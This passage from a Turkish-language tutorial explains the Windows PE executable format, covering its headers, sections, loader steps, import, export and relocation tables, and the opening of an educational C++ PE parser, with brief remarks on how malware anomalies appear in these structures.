- Kodun **nerede başladığını** bulur
- Hangi bellek bölgelerinin **okunabilir/yazılabilir/çalıştırılabilir** olduğunu ayarlar

### 🔬 Teknik Derinlik

PE formatının tarihi MS-DOS'a kadar uzanır. Geriye uyumluluk nedeniyle her PE dosyası hâlâ bir **DOS header** ile başlar. Genel yapı:

```
┌──────────────────────────────────────┐  Offset 0x0000
│          DOS HEADER (64 byte)        │
│  e_magic = "MZ" (0x5A4D)            │
│  e_lfanew = NT Header'ın offset'i   │
├──────────────────────────────────────┤  
│          DOS STUB (değişken)         │
│  "This program cannot be run in     │
│   DOS mode." mesajını yazdırır      │
├──────────────────────────────────────┤  e_lfanew offset'i
│         PE SIGNATURE (4 byte)        │
│  "PE\0\0" (0x00004550)              │
├──────────────────────────────────────┤
│      FILE HEADER (20 byte)           │
│  Machine, NumberOfSections,          │
│  TimeDateStamp, Characteristics      │
├──────────────────────────────────────┤
│     OPTIONAL HEADER (240 byte x64)   │
│  AddressOfEntryPoint, ImageBase,     │
│  SectionAlignment, DataDirectory[]   │
├──────────────────────────────────────┤
│      SECTION TABLE                   │
│  .text  .data  .rdata  .rsrc ...     │
│  Her section: 40 byte header         │
├──────────────────────────────────────┤
│                                      │
│       SECTION DATA (ham veri)        │
│  Kod, veri, kaynaklar, import/export │
│                                      │
└──────────────────────────────────────┘
```

---

## 10.2 — DOS Header: IMAGE_DOS_HEADER

### 🏘️ Köylü Mantığı

Her kitabın ilk sayfasında yayınevi logosu ve "Bu kitabı fotokopi ile çoğaltmak yasaktır" gibi bir uyarı bulunur. Kimse bu sayfayı okumaz ama kitap bu sayfa olmadan basılmaz.

DOS Header da aynıdır. Modern Windows programları için anlamsızdır ama **olmak zorundadır** — geriye uyumluluk.

### 🔬 Teknik Derinlik

```cpp
// winnt.h'den IMAGE_DOS_HEADER yapısı (64 byte):
typedef struct _IMAGE_DOS_HEADER {
    WORD  e_magic;      // +0x00: "MZ" imzası (0x5A4D) — Mark Zbikowski'nin baş harfleri
    WORD  e_cblp;       // +0x02: Son sayfadaki byte sayısı
    WORD  e_cp;         // +0x04: Dosyadaki sayfa sayısı (512-byte sayfalar)
    WORD  e_crlc;       // +0x06: Relocation girişi sayısı
    WORD  e_cparhdr;    // +0x08: Header boyutu (paragraf cinsinden, 16 byte)
    WORD  e_minalloc;   // +0x0A: Gereken minimum ek bellek (paragraf)
    WORD  e_maxalloc;   // +0x0C: Gereken maksimum ek bellek
    WORD  e_ss;         // +0x0E: Başlangıç SS (Stack Segment) değeri
    WORD  e_sp;         // +0x10: Başlangıç SP (Stack Pointer) değeri
    WORD  e_csum;       // +0x12: Checksum
    WORD  e_ip;         // +0x14: Başlangıç IP (Instruction Pointer) değeri
    WORD  e_cs;         // +0x16: Başlangıç CS (Code Segment) değeri
    WORD  e_lfarlc;     // +0x18: Relocation tablosunun dosya adresi
    WORD  e_ovno;       // +0x1A: Overlay numarası
    WORD  e_res[4];     // +0x1C: Ayrılmış (reserved)
    WORD  e_oemid;      // +0x24: OEM tanımlayıcı
    WORD  e_oeminfo;    // +0x26: OEM bilgisi
    WORD  e_res2[10];   // +0x28: Ayrılmış (reserved)
    LONG  e_lfanew;     // +0x3C: ★ PE Header'ın dosya offset'i ★
} IMAGE_DOS_HEADER;
// sizeof(IMAGE_DOS_HEADER) == 64 byte
```

**Kritik alanlar:**

| Alan | Offset | Değer | Açıklama |
|------|--------|-------|----------|
| `e_magic` | 0x00 | `0x5A4D` ("MZ") | DOS çalıştırılabilir imzası. Bu yoksa Windows dosyayı reddeder. |
| `e_lfanew` | 0x3C | Değişken (genellikle 0x80-0x100) | PE Header'ın dosya içindeki offset'i. **En önemli alan.** |

Diğer alanlar (e_cblp, e_cp, e_ss, e_sp vs.) sadece DOS ortamında anlamlıdır. Modern PE dosyalarında genellikle sıfırdır.

**Hex dump örneği** (notepad.exe'nin ilk 64 byte'ı):
```
Offset    00 01 02 03 04 05 06 07  08 09 0A 0B 0C 0D 0E 0F
────────  ── ── ── ── ── ── ── ──  ── ── ── ── ── ── ── ──
00000000  4D 5A 90 00 03 00 00 00  04 00 00 00 FF FF 00 00  MZ..............
00000010  B8 00 00 00 00 00 00 00  40 00 00 00 00 00 00 00  ........@.......
00000020  00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  ................
00000030  00 00 00 00 00 00 00 00  00 00 00 00 F8 00 00 00  ............ø...
                                               ^^^^^^^^
                                               e_lfanew = 0x000000F8
                                               → PE Header offset 0xF8'da
```

---

## 10.3 — NT Headers: PE Signature + File Header + Optional Header

### 🏘️ Köylü Mantığı

Kargo etiketinin ayrıntılı bölümü burası. Üç parçadan oluşur:
1. **Damga (PE Signature):** "Bu gerçekten bir PE dosyasıdır" onayı
2. **Genel bilgi (File Header):** Hangi işlemci için derlenmiş, kaç bölümü var
3. **Detaylı talimat (Optional Header):** Programın bellekte nereye yükleneceği, giriş noktası nerede, hangi DLL'lere ihtiyaç duyuyor

### 🔬 Teknik Derinlik

#### 10.3.1 — PE Signature

```cpp
// e_lfanew offset'inde 4 byte PE imzası:
DWORD Signature; // 0x00004550 → ASCII: "PE\0\0"
```

Bu imza yoksa veya farklıysa, Windows loader dosyayı çalıştırmayı reddeder.

#### 10.3.2 — IMAGE_FILE_HEADER (COFF Header — 20 byte)

```cpp
typedef struct _IMAGE_FILE_HEADER {
    WORD  Machine;              // +0x00: Hedef mimari
    WORD  NumberOfSections;     // +0x02: Section sayısı
    DWORD TimeDateStamp;        // +0x04: Derleme zamanı (Unix epoch)
    DWORD PointerToSymbolTable; // +0x08: COFF sembol tablosu (genellikle 0)
    DWORD NumberOfSymbols;      // +0x0C: Sembol sayısı (genellikle 0)
    WORD  SizeOfOptionalHeader; // +0x10: Optional Header boyutu
    WORD  Characteristics;      // +0x12: Dosya özellikleri (bayraklar)
} IMAGE_FILE_HEADER;
// sizeof == 20 byte
```

**Machine sabitleri:**

| Sabit | Değer | Mimari |
|-------|-------|--------|
| `IMAGE_FILE_MACHINE_I386` | `0x014C` | x86 (32-bit) |
| `IMAGE_FILE_MACHINE_AMD64` | `0x8664` | x86-64 (64-bit) |
| `IMAGE_FILE_MACHINE_ARM64` | `0xAA64` | ARM64 (Windows on ARM) |

**Characteristics bayrakları:**

| Bayrak | Değer | Anlam |
|--------|-------|-------|
| `IMAGE_FILE_EXECUTABLE_IMAGE` | `0x0002` | Çalıştırılabilir dosya (link hataları yok) |
| `IMAGE_FILE_LARGE_ADDRESS_AWARE` | `0x0020` | 2 GB'den büyük adres kullanabilir |
| `IMAGE_FILE_DLL` | `0x2000` | DLL dosyası |
| `IMAGE_FILE_SYSTEM` | `0x1000` | Sistem dosyası (driver gibi) |

#### 10.3.3 — IMAGE_OPTIONAL_HEADER64 (240 byte)

"Optional" adına rağmen, çalıştırılabilir dosyalarda **zorunludur**. Sadece COFF object dosyalarında isteğe bağlıdır.

```cpp
typedef struct _IMAGE_OPTIONAL_HEADER64 {
    // === Standard Fields ===
    WORD  Magic;                    // +0x00: 0x020B (PE32+) veya 0x010B (PE32)
    BYTE  MajorLinkerVersion;       // +0x02
    BYTE  MinorLinkerVersion;       // +0x03
    DWORD SizeOfCode;               // +0x04: Tüm kod section'larının toplam boyutu
    DWORD SizeOfInitializedData;    // +0x08: Başlangıç değeri olan veri
    DWORD SizeOfUninitializedData;  // +0x0C: BSS boyutu
    DWORD AddressOfEntryPoint;      // +0x10: ★ RVA — programın giriş noktası ★
    DWORD BaseOfCode;               // +0x14: Kod bölümünün RVA'sı

    // === Windows-Specific Fields ===
    ULONGLONG ImageBase;            // +0x18: ★ Tercih edilen yükleme adresi ★
    DWORD SectionAlignment;         // +0x20: Bellekteki hizalama (genellikle 0x1000 = 4 KB)
    DWORD FileAlignment;            // +0x24: Dosyadaki hizalama (genellikle 0x200 = 512 B)
    WORD  MajorOperatingSystemVersion; // +0x28
    WORD  MinorOperatingSystemVersion; // +0x2A
    WORD  MajorImageVersion;        // +0x2C
    WORD  MinorImageVersion;        // +0x2E
    WORD  MajorSubsystemVersion;    // +0x30
    WORD  MinorSubsystemVersion;    // +0x32
    DWORD Win32VersionValue;        // +0x34: Ayrılmış (0)
    DWORD SizeOfImage;              // +0x38: ★ Bellekteki toplam image boyutu ★
    DWORD SizeOfHeaders;            // +0x3C: Tüm header'ların toplam boyutu
    DWORD CheckSum;                 // +0x40: Dosya checksum'ı (driver'larda zorunlu)
    WORD  Subsystem;                // +0x42: GUI, CUI, driver vs.
    WORD  DllCharacteristics;       // +0x44: ★ ASLR, DEP, CFG bayrakları ★
    ULONGLONG SizeOfStackReserve;   // +0x48: Thread stack boyutu (reserve)
    ULONGLONG SizeOfStackCommit;    // +0x50: Thread stack boyutu (commit)
    ULONGLONG SizeOfHeapReserve;    // +0x58: Process heap boyutu (reserve)
    ULONGLONG SizeOfHeapCommit;     // +0x60: Process heap boyutu (commit)
    DWORD LoaderFlags;              // +0x68: Kullanılmıyor
    DWORD NumberOfRvaAndSizes;      // +0x6C: DataDirectory dizisinin boyutu (16)

    // === Data Directories ===
    IMAGE_DATA_DIRECTORY DataDirectory[16]; // +0x70: 16 giriş × 8 byte = 128 byte
} IMAGE_OPTIONAL_HEADER64;
```

**Kritik alanlar detayı:**

| Alan | Önem | Açıklama |
|------|------|----------|
| `AddressOfEntryPoint` | ★★★★★ | Programın çalışmaya başladığı RVA. `main()` değil — CRT başlangıç kodu (`mainCRTStartup`). Malware genellikle burayı değiştirir. |
| `ImageBase` | ★★★★★ | EXE: genellikle `0x140000000` (x64). DLL: `0x180000000`. ASLR aktifse loader farklı adrese yükleyebilir. |
| `SectionAlignment` | ★★★★ | Bellekte section'lar bu değerin katlarına hizalanır. Genellikle sayfa boyutu (4 KB = 0x1000). |
| `FileAlignment` | ★★★ | Dosyada section verileri bu değerin katlarına hizalanır. Genellikle 512 byte (0x200). |
| `DllCharacteristics` | ★★★★★ | Güvenlik bayrakları — Bölüm 24'te kritik olacak. |

**DllCharacteristics güvenlik bayrakları:**

| Bayrak | Değer | Anlam | Güvenlik Etkisi |
|--------|-------|-------|-----------------|
| `IMAGE_DLLCHARACTERISTICS_HIGH_ENTROPY_VA` | `0x0020` | 64-bit ASLR | Daha geniş entropy |
| `IMAGE_DLLCHARACTERISTICS_DYNAMIC_BASE` | `0x0040` | ASLR aktif | Yükleme adresi rastgele |
| `IMAGE_DLLCHARACTERISTICS_NX_COMPAT` | `0x0100` | DEP/NX aktif | Stack/heap çalıştırılamaz |
| `IMAGE_DLLCHARACTERISTICS_NO_SEH` | `0x0400` | SEH kullanılmıyor | SEH overwrite saldırısı engellenir |
| `IMAGE_DLLCHARACTERISTICS_GUARD_CF` | `0x4000` | Control Flow Guard | Dolaylı çağrı doğrulaması |

#### 10.3.4 — Data Directory Tablosu

Optional Header'ın sonundaki 16 girişlik dizi, PE'nin en önemli yapılarına işaret eder:

```cpp
typedef struct _IMAGE_DATA_DIRECTORY {
    DWORD VirtualAddress;  // İlgili yapının RVA'sı
    DWORD Size;           // Yapının boyutu (byte)
} IMAGE_DATA_DIRECTORY;
```

| Index | Sabit Adı | İçerik | Önem |
|-------|-----------|--------|------|
| 0 | `IMAGE_DIRECTORY_ENTRY_EXPORT` | Export tablosu (DLL'ler için) | ★★★★★ |
| 1 | `IMAGE_DIRECTORY_ENTRY_IMPORT` | Import tablosu | ★★★★★ |
| 2 | `IMAGE_DIRECTORY_ENTRY_RESOURCE` | Kaynaklar (ikon, string, dialog) | ★★★ |
| 3 | `IMAGE_DIRECTORY_ENTRY_EXCEPTION` | Exception handler tablosu | ★★★★ |
| 4 | `IMAGE_DIRECTORY_ENTRY_SECURITY` | Authenticode dijital imza | ★★★★ |
| 5 | `IMAGE_DIRECTORY_ENTRY_BASERELOC` | Base relocation tablosu | ★★★★★ |
| 6 | `IMAGE_DIRECTORY_ENTRY_DEBUG` | Debug bilgisi (PDB yolu) | ★★★ |
| 9 | `IMAGE_DIRECTORY_ENTRY_TLS` | Thread Local Storage | ★★★ |
| 10 | `IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG` | Load config (SEH, CFG tabloları) | ★★★★ |
| 12 | `IMAGE_DIRECTORY_ENTRY_IAT` | Import Address Table | ★★★★★ |
| 14 | `IMAGE_DIRECTORY_ENTRY_COM_DESCRIPTOR` | .NET CLR header | ★★ |

---

## 10.4 — RVA, VA ve File Offset: Adres Dönüşümü

### 🏘️ Köylü Mantığı

Bir apartmanda daire numaraları var: Daire 1, Daire 2, Daire 3... Bu numaralar **binanın başlangıcına göre** verilmiştir. Eğer bina Atatürk Caddesi No:50'deyse, Daire 3'ün gerçek adresi "Atatürk Caddesi No:50, Daire 3" olur.

- **RVA (Relative Virtual Address)** = Daire numarası (binanın başlangıcına göre)
- **VA (Virtual Address)** = Tam adres = Cadde + Bina No + Daire No
- **ImageBase** = Binanın cadde üzerindeki adresi
- **File Offset** = Dosyadaki fiziksel konum (farklı hizalama yüzünden RVA'dan farklıdır!)

Formül: `VA = ImageBase + RVA`

### 🔬 Teknik Derinlik

**RVA → File Offset dönüşümü** (kritik işlem):

Bellekte section'lar `SectionAlignment` (0x1000) ile hizalanır. Dosyada ise `FileAlignment` (0x200) ile. Bu hizalama farkı, RVA ile dosya offset'inin **farklı** olmasına neden olur.

```
Dönüşüm Algoritması:

1. Verilen RVA'nın hangi section'a düştüğünü bul
   (Section.VirtualAddress <= RVA < Section.VirtualAddress + Section.VirtualSize)

2. Section içindeki offset'i hesapla:
   offset_in_section = RVA - Section.VirtualAddress

3. Dosya offset'ini hesapla:
   file_offset = Section.PointerToRawData + offset_in_section
```

Örnek:
```
Section: .text
  VirtualAddress   = 0x1000  (bellekte 0x1000'dan başlar)
  PointerToRawData = 0x400   (dosyada 0x400'den başlar)
  VirtualSize      = 0x5000

RVA = 0x2345
→ Bu .text section'ında (0x1000 <= 0x2345 < 0x6000) ✓
→ offset_in_section = 0x2345 - 0x1000 = 0x1345
→ file_offset = 0x400 + 0x1345 = 0x1745
```

---

## 10.5 — Section Table: Programın Bölümleri

### 🏘️ Köylü Mantığı

Bir evin odaları gibi düşünün: oturma odası, yatak odası, mutfak, banyo. Her oda farklı amaç için kullanılır ve farklı kurallara sahiptir (mutfakta uyunmaz, banyoda yemek yenmez).

PE dosyasındaki section'lar da aynıdır. Her biri farklı türde veri barındırır ve farklı **erişim izinlerine** sahiptir.

### 🔬 Teknik Derinlik

```cpp
typedef struct _IMAGE_SECTION_HEADER {
    BYTE  Name[8];                 // +0x00: Section adı (".text", ".data" vs.)
    union {
        DWORD PhysicalAddress;
        DWORD VirtualSize;         // +0x08: Bellekteki gerçek boyut (padding yok)
    } Misc;
    DWORD VirtualAddress;          // +0x0C: ★ Bellekteki RVA ★
    DWORD SizeOfRawData;           // +0x10: Dosyadaki boyut (FileAlignment'a yuvarlanmış)
    DWORD PointerToRawData;        // +0x14: ★ Dosyadaki offset ★
    DWORD PointerToRelocations;    // +0x18: Relocation tablosu (obj dosyaları için)
    DWORD PointerToLinenumbers;    // +0x1C: Satır numaraları (kullanılmıyor)
    WORD  NumberOfRelocations;     // +0x20: Relocation sayısı
    WORD  NumberOfLinenumbers;     // +0x22: Satır numarası sayısı
    DWORD Characteristics;         // +0x24: ★ Erişim izinleri ve bayraklar ★
} IMAGE_SECTION_HEADER;
// sizeof == 40 byte
```

**Standart section'lar:**

| Section | İçerik | Tipik İzinler | Characteristics |
|---------|--------|--------------|-----------------|
| `.text` | Makine kodu (derlenmiş fonksiyonlar) | Read + Execute | `0x60000020` |
| `.data` | Başlangıç değeri olan global değişkenler | Read + Write | `0xC0000040` |
| `.rdata` | Salt okunur veriler (string'ler, vtable'lar) | Read Only | `0x40000040` |
| `.bss` | Başlangıç değeri olmayan global değişkenler | Read + Write | `0xC0000080` |
| `.rsrc` | Kaynaklar (ikon, menü, dialog, version info) | Read Only | `0x40000040` |
| `.reloc` | Base relocation tablosu (ASLR için gerekli) | Read Only + Discardable | `0x42000040` |
| `.edata` | Export tablosu (DLL'lerde) | Read Only | `0x40000040` |
| `.idata` | Import tablosu | Read + Write | `0xC0000040` |
| `.tls` | Thread Local Storage | Read + Write | `0xC0000040` |
| `.pdata` | Exception handler bilgileri (x64) | Read Only | `0x40000040` |

**Characteristics bayrakları:**

| Bayrak | Değer | Anlam |
|--------|-------|-------|
| `IMAGE_SCN_CNT_CODE` | `0x00000020` | Çalıştırılabilir kod içerir |
| `IMAGE_SCN_CNT_INITIALIZED_DATA` | `0x00000040` | Başlatılmış veri içerir |
| `IMAGE_SCN_CNT_UNINITIALIZED_DATA` | `0x00000080` | Başlatılmamış veri (BSS) |
| `IMAGE_SCN_MEM_EXECUTE` | `0x20000000` | Çalıştırılabilir |
| `IMAGE_SCN_MEM_READ` | `0x40000000` | Okunabilir |
| `IMAGE_SCN_MEM_WRITE` | `0x80000000` | Yazılabilir |
| `IMAGE_SCN_MEM_DISCARDABLE` | `0x02000000` | Yüklendikten sonra atılabilir |

> **🔴 Güvenlik Notu:** Bir section'ın hem `EXECUTE` hem `WRITE` iznine sahip olması (`0xE0000020`) **son derece şüphelidir**. Meşru programlar bunu nadiren yapar. Bu bayrak kombinasyonu, **self-modifying code** veya **packed/encrypted malware** işaretidir. AV/EDR yazılımları bunu kırmızı bayrak olarak değerlendirir.

---

## 10.6 — PE Loader: Windows Bir EXE'yi Nasıl Yükler?

### 🔬 Teknik Derinlik

`CreateProcess()` çağrıldığında Windows loader şu adımları izler:

```
CreateProcess("program.exe") çağrıldı
│
▼
[1] Dosyayı aç ve DOS Header'ı oku
    → e_magic == "MZ" mi? (Evet → devam / Hayır → hata)
    → e_lfanew'den PE Header offset'ini bul
│
▼
[2] NT Headers'ı doğrula
    → PE Signature == "PE\0\0" mi?
    → Machine tipi mevcut CPU ile uyumlu mu?
    → Subsystem uygun mu? (GUI/CUI/Driver)
│
▼
[3] Bellek ayır
    → ImageBase adresine SizeOfImage kadar sanal bellek ayır
    → Eğer ImageBase meşgulse → farklı adres seç (ASLR)
    → Bu durumda relocation gerekecek
│
▼
[4] Section'ları belleğe map et
    → Her section header okunur
    → Dosyadan (PointerToRawData) belleğe (VirtualAddress) kopyalanır
    → Section izinleri (Characteristics) sayfa seviyesinde uygulanır
│
▼
[5] Import'ları çözümle (IAT'yi doldur)
    → Import Directory okunur
    → Her imported DLL yüklenir (LoadLibrary)
    → Her imported fonksiyonun adresi bulunur (GetProcAddress)
    → IAT (Import Address Table) fonksiyon adresleriyle doldurulur
│
▼
[6] Relocation uygula (ImageBase değiştiyse)
    → Base Relocation tablosu okunur
    → Tüm mutlak adresler yeni ImageBase'e göre düzeltilir
│
▼
[7] TLS callback'leri çalıştır (varsa)
    → DLL_PROCESS_ATTACH için TLS callback fonksiyonları çağrılır
    → ⚠ Malware bazen entry point'ten ÖNCE burada çalışır!
│
▼
[8] Entry Point'e atla
    → AddressOfEntryPoint + gerçek ImageBase = giriş adresi
    → EXE: CRT initialization → main()/WinMain()
    → DLL: DllMain(DLL_PROCESS_ATTACH)
```

---

*Bölüm 10 Kısım 2'de devam ediyor: C++ ile PE Parser Yazma, Import/Export tablosu analizi, malware'da PE anomalileri...*


# BÖLÜM 10 (Devam): Import/Export Tabloları, PE Parser ve Malware Anomalileri

---

## 10.7 — Import Tablosu: Programın Dış Bağımlılıkları

### 🏘️ Köylü Mantığı

Bir fabrika düşünün. Bu fabrika kendi ürünlerini üretiyor ama bazı hammaddeleri dışarıdan alıyor: çelik A firmasından, plastik B firmasından, cam C firmasından. Fabrikanın bir "tedarikçi listesi" var — her tedarikçi için firma adı ve alınan malzemeler yazılı.

PE dosyasındaki **Import Table** bu tedarikçi listesidir. "Ben kernel32.dll'den `CreateFileW` fonksiyonunu, ntdll.dll'den `NtQuerySystemInformation` fonksiyonunu kullanıyorum" der.

### 🔬 Teknik Derinlik

Import mekanizması üç yapıdan oluşur:

#### 10.7.1 — Import Directory Table

```cpp
// Her imported DLL için bir giriş:
typedef struct _IMAGE_IMPORT_DESCRIPTOR {
    union {
        DWORD Characteristics;
        DWORD OriginalFirstThunk;  // +0x00: ★ ILT (Import Lookup Table) RVA ★
    };                             //        Orijinal fonksiyon isimlerini tutar
    DWORD TimeDateStamp;           // +0x04: Bağlama zamanı (bound import için)
    DWORD ForwarderChain;          // +0x08: Forwarder zinciri indeksi
    DWORD Name;                    // +0x0C: ★ DLL adının RVA'sı ★ (ASCII string)
    DWORD FirstThunk;              // +0x10: ★ IAT (Import Address Table) RVA ★
                                   //        Çalışma zamanında gerçek adreslerle doldurulur
} IMAGE_IMPORT_DESCRIPTOR;
// sizeof == 20 byte
// Dizi sonunda tamamı sıfır olan bir giriş bulunur (null terminator)
```

**ILT vs IAT — Kritik Fark:**

```
DOSYA DURUMUNDA (diskte):
  ILT (OriginalFirstThunk)     IAT (FirstThunk)
  ┌────────────────────┐       ┌────────────────────┐
  │ "CreateFileW" hint │       │ "CreateFileW" hint │  ← İkisi de aynı
  │ "ReadFile" hint    │       │ "ReadFile" hint    │
  │ "CloseHandle" hint │       │ "CloseHandle" hint │
  │ NULL               │       │ NULL               │
  └────────────────────┘       └────────────────────┘

BELLEĞE YÜKLENDİKTEN SONRA (loader IAT'yi doldurur):
  ILT (OriginalFirstThunk)     IAT (FirstThunk)
  ┌────────────────────┐       ┌──────────────────────┐
  │ "CreateFileW" hint │       │ 0x00007FFA12345678   │ ← Gerçek adres!
  │ "ReadFile" hint    │       │ 0x00007FFA12346ABC   │ ← Gerçek adres!
  │ "CloseHandle" hint │       │ 0x00007FFA12347DEF   │ ← Gerçek adres!
  │ NULL               │       │ NULL                 │
  └────────────────────┘       └──────────────────────┘
```

Programınızdaki `CreateFileW()` çağrısı aslında IAT üzerinden dolaylı bir çağrıdır:

```nasm
; Derleyicinin ürettiği kod:
call    qword ptr [rip + IAT_CreateFileW]  ; IAT'deki adresi oku ve çağır
; IAT'de: 0x00007FFA12345678 → kernel32!CreateFileW gerçek adresi
```

> **🔴 IAT Hooking:** EDR/AV yazılımları IAT'deki adresleri kendi fonksiyonlarıyla değiştirerek tüm API çağrılarını izleyebilir. Bu tekniği Bölüm 27'de derinlemesine inceleyeceğiz.

#### 10.7.2 — Import Lookup Table (ILT) Girişleri

Her ILT/IAT girişi 8 byte'tır (x64'te) ve iki şekilde import yapılabilir:

```cpp
// Bit 63 (MSB) = Ordinal Flag
// Eğer bit 63 = 1 → Import by ordinal (numara ile)
// Eğer bit 63 = 0 → Import by name (isim ile)

// Import by name durumunda, alt 31 bit bir IMAGE_IMPORT_BY_NAME yapısına RVA'dır:
typedef struct _IMAGE_IMPORT_BY_NAME {
    WORD  Hint;      // +0x00: Export tablosundaki tahmini indeks (hızlı arama için)
    CHAR  Name[1];   // +0x02: Fonksiyon adı (null-terminated ASCII string)
} IMAGE_IMPORT_BY_NAME;
```

---

## 10.8 — Export Tablosu: DLL'in Sunduğu Fonksiyonlar

### 🏘️ Köylü Mantığı

Import tablosu "ben ne alıyorum" listesiydi. Export tablosu ise "ben ne satıyorum" listesidir. Bir DLL, diğer programlara "şu fonksiyonlarımı kullanabilirsiniz" der.

### 🔬 Teknik Derinlik

```cpp
typedef struct _IMAGE_EXPORT_DIRECTORY {
    DWORD Characteristics;         // +0x00: Bayraklar (genellikle 0)
    DWORD TimeDateStamp;           // +0x04: Export tablosu oluşturma zamanı
    WORD  MajorVersion;            // +0x08
    WORD  MinorVersion;            // +0x0A
    DWORD Name;                    // +0x0C: ★ DLL adının RVA'sı ★
    DWORD Base;                    // +0x10: Ordinal başlangıç numarası
    DWORD NumberOfFunctions;       // +0x14: Export edilen fonksiyon sayısı
    DWORD NumberOfNames;           // +0x18: İsimle export edilen fonksiyon sayısı
    DWORD AddressOfFunctions;      // +0x1C: ★ Export Address Table (EAT) RVA'sı ★
    DWORD AddressOfNames;          // +0x20: ★ Export Name Table RVA'sı ★
    DWORD AddressOfNameOrdinals;   // +0x24: ★ Ordinal tablosu RVA'sı ★
} IMAGE_EXPORT_DIRECTORY;
```

**Fonksiyon isimden adresi bulma algoritması (GetProcAddress mantığı):**

```
1. AddressOfNames tablosundaki string'leri tara
2. Hedef ismi bul → index = i
3. AddressOfNameOrdinals[i] → ordinal = j
4. AddressOfFunctions[j] → fonksiyonun RVA'sı
5. RVA + ImageBase = fonksiyonun gerçek adresi
```

```
Export Name Table:          Ordinal Table:      Export Address Table:
[0] "CreateFileW"    →     [0] = 5        →    [5] = 0x000234A0
[1] "CloseHandle"    →     [1] = 2        →    [2] = 0x000156B0
[2] "ReadFile"       →     [2] = 8        →    [8] = 0x000389C0
```

> **Forwarder:** EAT'deki adres, export section'ının **içine** düşüyorsa, bu bir forwarder'dır. Örnek: `kernel32.dll!HeapAlloc` → `"ntdll.RtlAllocateHeap"` string'ine forward edilir. Loader bu string'i parse eder ve ntdll'deki gerçek fonksiyona yönlendirir.

---

## 10.9 — Base Relocation: ASLR'nin Altyapısı

### 🏘️ Köylü Mantığı

Bir mektup yazdınız ve içinde "evimin adresi Atatürk Cad. No:50" diye yazdınız. Ama sonra taşındınız. Şimdi mektuptaki tüm adres referanslarını güncellemeniz gerekiyor. Relocation tablosu, "mektuptaki hangi satırlarda adres var" listesidir.

### 🔬 Teknik Derinlik

PE dosyası `ImageBase` adresine yüklenmediyse (ASLR veya adres çakışması yüzünden), koddaki tüm **mutlak adresler** güncellenmek zorundadır.

```
Fark (delta) = Gerçek yükleme adresi - Tercih edilen ImageBase

Örnek:
  ImageBase (tercih edilen): 0x0000000140000000
  Gerçek yükleme adresi:     0x00007FF6A3B40000
  Delta = 0x00007FF6A3B40000 - 0x0000000140000000 = 0x00007FF563B40000

  Koddaki eski adres: 0x0000000140005678
  Düzeltilmiş adres:  0x0000000140005678 + delta = 0x00007FF6A3B45678
```

```cpp
// Relocation tablosu yapısı:
typedef struct _IMAGE_BASE_RELOCATION {
    DWORD VirtualAddress;  // Bu blokun uygulandığı sayfa RVA'sı (4 KB hizalı)
    DWORD SizeOfBlock;     // Blok boyutu (header + girişler)
    // WORD  TypeOffset[1]; // Değişken sayıda type+offset çifti
} IMAGE_BASE_RELOCATION;

// Her TypeOffset girişi (16 bit):
// Üst 4 bit  = Relocation tipi
// Alt 12 bit = Sayfa içindeki offset

// Tipler:
// 0  = IMAGE_REL_BASED_ABSOLUTE  → Padding, ignore et
// 3  = IMAGE_REL_BASED_HIGHLOW   → 32-bit düzeltme (x86)
// 10 = IMAGE_REL_BASED_DIR64     → 64-bit düzeltme (x64) ★ En yaygın ★
```

---

## 10.10 — 🏭 Atölye: C++ ile PE Parser

Aşağıda, bir PE dosyasını parse eden **çalışan** C++ programı bulunmaktadır. Her fonksiyonun ne yaptığı ve neden o şekilde yazıldığı açıklanmıştır.

```cpp
// pe_parser.cpp — Eğitim amaçlı PE format parser
// Derleme (MSVC): cl /EHsc /W4 /std:c++17 pe_parser.cpp
// Derleme (MinGW): g++ -std=c++17 -Wall pe_parser.cpp -o pe_parser.exe
//
// Kullanım: pe_parser.exe <dosya_yolu>
// Örnek:    pe_parser.exe C:\Windows\System32\notepad.exe

#include <Windows.h>
#include <iostream>
#include <fstream>
#include <vector>
#include <string>
#include <iomanip>
#include <ctime>

// ─────────────────────────────────────────────────────────────
// Yardımcı: Dosyanın tamamını belleğe oku
// Neden vector<uint8_t>? → RAII ile otomatik bellek yönetimi.
// Ham byte dizisi olduğu için uint8_t kullanıyoruz.
// ─────────────────────────────────────────────────────────────
std::vector<uint8_t> ReadFileToMemory(const std::string& path) {
    // ios::binary → satır sonu dönüşümü yapma (byte'ları olduğu gibi oku)
    // ios::ate → dosya sonuna konumlan (boyutu öğrenmek için)
    std::ifstream file(path, std::ios::binary | std::ios::ate);
    if (!file.is_open()) {
        std::cerr << "HATA: Dosya acilamadi: " << path << std::endl;
        return {};
    }
    
    // tellg() → dosya sonunda olduğumuz için, dosya boyutunu verir
    auto size = file.tellg();
    file.seekg(0, std::ios::beg);  // başa dön
    
    std::vector<uint8_t> buffer(static_cast<size_t>(size));
    file.read(reinterpret_cast<char*>(buffer.data()), size);
    return buffer;
}

// ─────────────────────────────────────────────────────────────
// RVA → File Offset dönüştürücü
// Bu fonksiyon olmadan import/export tablolarını okuyamazsınız.
// ─────────────────────────────────────────────────────────────
DWORD RvaToFileOffset(DWORD rva, 
                       IMAGE_SECTION_HEADER* sections, 
                       WORD numSections) {
    for (WORD i = 0; i < numSections; i++) {
        DWORD secStart = sections[i].VirtualAddress;
        DWORD secEnd = secStart + sections[i].Misc.VirtualSize;
        
        if (rva >= secStart && rva < secEnd) {
            // RVA bu section'ın içinde
            DWORD offset = rva - secStart;
            return sections[i].PointerToRawData + offset;
        }
    }
    return 0; // Bulunamadı
}

// ─────────────────────────────────────────────────────────────
// Section Characteristics'i okunabilir stringe çevir
// ─────────────────────────────────────────────────────────────
std::string CharacteristicsToString(DWORD ch) {
    std::string result;
    if (ch & IMAGE_SCN_MEM_READ)    result += "R";
    if (ch & IMAGE_SCN_MEM_WRITE)   result += "W";
    if (ch & IMAGE_SCN_MEM_EXECUTE) result += "X";
    if (ch & IMAGE_SCN_CNT_CODE)    result += " [CODE]";
    if (ch & IMAGE_SCN_CNT_INITIALIZED_DATA)   result += " [IDATA]";
    if (ch & IMAGE_SCN_CNT_UNINITIALIZED_DATA) result += " [UDATA]";
    if (ch & IMAGE_SCN_MEM_DISCARDABLE)        result += " [DISCARD]";
    return result;
}

int main(int argc, char* argv[]) {
    if (argc < 2) {
        std::cout << "Kullanim: " << argv[0] << " <PE_dosyasi>" << std::endl;
        std::cout << "Ornek  : " << argv[0] 
                  << " C:\\Windows\\System32\\notepad.exe" << std::endl;
        return 1;
    }

    // ── 1. Dosyayı belleğe oku ──
    auto fileData = ReadFileToMemory(argv[1]);
